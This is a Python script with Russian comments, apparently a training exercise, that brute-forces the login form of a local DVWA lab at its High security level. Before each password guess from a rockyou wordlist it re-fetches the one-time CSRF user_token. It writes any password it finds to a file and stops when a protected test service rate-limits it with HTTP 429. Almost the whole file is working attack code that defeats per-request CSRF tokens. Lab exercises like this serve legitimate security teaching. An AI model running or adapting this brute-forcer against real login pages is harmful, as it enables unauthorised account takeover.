"""Учебный переборщик для формы Bruteforce локального DVWA (CWE-307).

Скрипт предназначен только для собственного стенда на 127.0.0.1:19004.
На уровне High DVWA выдаёт одноразовый user_token, поэтому токен
запрашивается заново перед каждой попыткой.

Дополнительно скрипт умеет работать с защищённым Flask-сервисом из
задачи 3 (JSON-токен, ответы 401/403/429). Это нужно только для
контрольного прогона: на шестой попытке сервис вернёт 429, и скрипт
завершится с сообщением «Пароль не найден», а не с ложным успехом.
"""

import argparse
import os
import re
import sys
from pathlib import Path

import requests

BASE_DIR = Path(__file__).resolve().parent
TARGET_URL = os.environ.get(
    "BRUTE_TARGET_URL", "http://127.0.0.1:19004/vulnerabilities/brute/"
)
USERNAME = os.environ.get("BRUTE_USERNAME", "admin")
WORDLIST_PATH = os.environ.get("BRUTE_WORDLIST", "rockyou.txt")

# Заглушка — реальный PHPSESSID подставляется только локально, не в git.
# Для запуска задайте переменную окружения DVWA_PHPSESSID.
COOKIES = {
    "PHPSESSID": os.environ.get("DVWA_PHPSESSID", "ВАШ_PHPSESSID_ЗДЕСЬ"),
    "security": "high",
}

TOKEN_PATTERN = r"name=['\"]user_token['\"]\s+value=['\"]([a-fA-F0-9]+)['\"]"
DVWA_FAILURE = "Username and/or password incorrect."
DVWA_SUCCESS = "Welcome to the password protected area"
SECURE_FAILURE = "Invalid credentials."


def get_csrf_token(session, target_url, cookies):
    """Получает user_token из HTML-формы DVWA или JSON защищённого сервиса."""
    try:
        response = session.get(target_url, cookies=cookies, timeout=10)
        if "application/json" in response.headers.get("Content-Type", ""):
            try:
                token = response.json().get("user_token")
            except ValueError:
                token = None
            if token:
                return token
        match = re.search(TOKEN_PATTERN, response.text)
        if match:
            return match.group(1)
        print("[-] user_token не найден. Уровень DVWA должен быть High.")
        return None
    except requests.exceptions.RequestException as e:
        print(f"[-] Ошибка получения токена: {e}")
        return None


def classify_response(response):
    """Возвращает success, failure или unknown без ложных срабатываний."""
    if "application/json" in response.headers.get("Content-Type", ""):
        try:
            data = response.json()
        except ValueError:
            return "unknown"
        if response.status_code == 200 and data.get("authenticated") is True:
            return "success"
        if data.get("error") in (SECURE_FAILURE, "Invalid or expired token."):
            return "failure"
        return "unknown"

    if response.status_code != 200:
        return "unknown"
    if DVWA_FAILURE in response.text:
        return "failure"
    # Одного отсутствия строки ошибки мало: редирект на login.php тоже её
    # не содержит. Поэтому успех подтверждается маркером страницы DVWA.
    if DVWA_SUCCESS in response.text:
        return "success"
    return "unknown"


def save_found_password(username, password):
    output = BASE_DIR / "found_password.txt"
    with output.open("w", encoding="utf-8") as out:
        out.write(f"Username: {username}\nPassword: {password}\n")
    return output


def parse_args(argv=None):
    parser = argparse.ArgumentParser(
        description="Перебор пароля локального DVWA или защищённого сервиса."
    )
    parser.add_argument("--url", default=TARGET_URL, help="URL формы входа")
    parser.add_argument("--username", default=USERNAME, help="Имя пользователя")
    parser.add_argument("--wordlist", default=WORDLIST_PATH, help="Путь к словарю")
    parser.add_argument(
        "--no-cookies",
        action="store_true",
        help="Не отправлять cookies (для Flask-сервиса из задачи 3)",
    )
    parser.add_argument(
        "--max-attempts",
        type=int,
        default=0,
        help="Ограничить число попыток (0 — весь словарь)",
    )
    return parser.parse_args(argv)


def brute_force(argv=None):
    args = parse_args(argv)
    target_url = args.url
    username = args.username
    cookies = {} if args.no_cookies else dict(COOKIES)

    if cookies and "ВАШ_PHPSESSID" in cookies["PHPSESSID"]:
        print("[-] Подставьте PHPSESSID: задайте DVWA_PHPSESSID или используйте --no-cookies.")
        return 2

    wordlist = Path(args.wordlist)
    if not wordlist.is_absolute():
        wordlist = BASE_DIR / wordlist

    try:
        with wordlist.open("r", encoding="utf-8", errors="ignore") as f:
            passwords = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[-] Словарь не найден: {wordlist}")
        return 1

    if args.max_attempts > 0:
        passwords = passwords[: args.max_attempts]

    print(f"[*] Перебор для '{username}', {len(passwords)} паролей из {wordlist}")

    session = requests.Session()
    if cookies:
        session.cookies.update(cookies)

    for idx, password in enumerate(passwords, 1):
        token = get_csrf_token(session, target_url, cookies)
        if not token:
            continue
        params = {
            "username": username,
            "password": password,
            "user_token": token,
            "Login": "Login",
        }
        try:
            response = session.get(target_url, params=params, timeout=10)
        except requests.exceptions.RequestException as e:
            print(f"[-] Сеть: {e}")
            continue

        if response.status_code == 429:
            retry_after = response.headers.get("Retry-After", "?")
            print(f"\n[-] HTTP 429: сервер ограничил попытки (Retry-After: {retry_after}).")
            print("[-] Пароль не найден.")
            return 0

        result = classify_response(response)
        if result == "success":
            print(f"\n[+] ПАРОЛЬ НАЙДЕН: '{password}'")
            output = save_found_password(username, password)
            print(f"[*] Сохранено в {output}")
            return 0
        if result == "unknown":
            print(f"[-] Неожиданный ответ HTTP {response.status_code}; попытка пропущена.")
        if idx % 10 == 0:
            print(f"[*] Проверено {idx}... ({password})")

    print("\n[-] Пароль не найден.")
    return 0


if __name__ == "__main__":
    sys.exit(brute_force())
